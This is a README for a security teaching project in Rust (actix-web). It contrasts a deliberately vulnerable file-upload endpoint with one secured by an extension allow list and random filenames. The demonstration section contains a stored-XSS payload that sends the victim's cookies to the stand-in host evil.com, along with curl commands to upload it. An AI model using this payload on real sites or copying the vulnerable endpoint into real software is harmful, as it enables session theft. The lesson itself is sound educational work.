
# Unrestricted File Upload in Rust with Actix-Web

This project demonstrates the security vulnerability known as "Unrestricted Upload of Files with Dangerous Types" and its mitigation, implemented in a Rust application using the `actix-web` framework.

An unrestricted file upload vulnerability occurs when an application fails to properly validate the types of files being uploaded. This can allow a threat actor to upload malicious files—such as HTML files with embedded scripts (for Cross-Site Scripting), server-side scripts (for Remote Code Execution), or malware—and have them hosted on the application's server.

This lesson contains a sample `actix-web` application with two distinct API endpoints:

  * A **vulnerable** endpoint that blindly accepts any file and saves it using its original name.
  * A **secure** endpoint that validates the file's MIME type and extension against an allow list and saves it with a newly generated random filename.

## ⚙️ Setting Up the Demo Application

**1. Prerequisites:**

  * Ensure you have Rust installed on your system. You can install it from [rust-lang.org](https://rust-lang.org).
  * A tool for making HTTP requests, like `curl`.

**2. Clone and Prepare the Project:**

```bash
# Clone the repository (or set up the project as described above)
# git clone <repository-url>
# cd <repository-directory>

# Create the necessary directories for file uploads
mkdir -p static/uploads/vulnerable
mkdir -p static/uploads/secure
```

**3. Run the Application:**

```bash
cargo run
```

The server will start on `http://127.0.0.1:8080`.

## 💥 Demonstrating the Vulnerability

We will simulate an attack where a user uploads a malicious HTML file to steal browser cookies. 

**1. Create the Malicious Payload:**
Create a file named `payload.html` with the following content. This script attempts to send the user's cookies to an external server.

```html
<script>
  var img = new Image();
  img.src="http://evil.com/cookiestealer?" + btoa(document.cookie);
  alert("Your cookies have been stolen!");
</script>
<h1>Hello from a malicious file!</h1>
```

**2. Upload the Payload to the Vulnerable Endpoint:**
Open a terminal and use `curl` to upload the `payload.html` file to the vulnerable endpoint. 

```bash
curl -F "file=@payload.html" http://127.0.0.1:8080/vulnerable/upload
```

**3. Analyze the Result:**
The server will respond with a success message and a URL to the uploaded file.

```json
{
  "message": "File uploaded to a vulnerable endpoint!",
  "url": "/static/uploads/vulnerable/payload.html"
}
```

The server accepted the `html` file without any checks and saved it with its original, dangerous name.

**4. Trigger the Attack:**
Open your web browser and navigate to the URL provided: `http://127.0.0.1:8080/static/uploads/vulnerable/payload.html`.

The browser will render the HTML and execute the embedded JavaScript, triggering the alert.  This demonstrates a stored Cross-Site Scripting (XSS) attack. An attacker could send this link to other users to steal their session cookies.

## ✅ Demonstrating the Mitigation

Now, we will see how the secure endpoint prevents this attack.

**1. Attempt to Upload the Malicious File:**
Use `curl` to upload the same `payload.html` file, but this time to the `/secure/upload` endpoint.

```bash
curl -F "file=@payload.html" http://127.0.0.1:8080/secure/upload
```

**2. Analyze the Result:**
The server will reject the file because its extension (`html`) is not on the allow list. You will receive a `400 Bad Request` response.

```json
{
  "error": "File extension not allowed.",
  "allowed_extensions": [
    "jpg",
    "jpeg",
    "png",
    "gif"
  ]
}
```

The application correctly identified the dangerous file type and blocked the upload. 

**3. Upload a Legitimate Image File:**
First, create a safe file to upload (e.g., a simple text file named `my-avatar.png` or a real image).

```bash
# For demonstration, we'll create a dummy file
echo "This is a fake PNG." > my-avatar.png
```

Now, upload this file to the secure endpoint:

```bash
curl -F "file=@my-avatar.png" http://127.0.0.1:8080/secure/upload
```

**4. Analyze the Secure Result:**
The server will accept the file and respond with a success message.

```json
{
  "message":"File uploaded securely!",
  "url":"/static/uploads/secure/a1b2c3d4-e5f6-a7b8-c9d0-e1f2a3b4c5d6.png",
  "filename":"a1b2c3d4-e5f6-a7b8-c9d0-e1f2a3b4c5d6.png"
}
```

Notice two key security measures here:

1.  **Validation:** The file was accepted only after its extension (`png`) was checked against the allow list.
2.  **Safe Filename:** The server did not use the original filename (`my-avatar.png`). Instead, it generated a unique, random filename (`a1b2c3d4-e5f6-a7b8-c9d0-e1f2a3b4c5d6.png`) to prevent any path traversal or filename-based attacks.
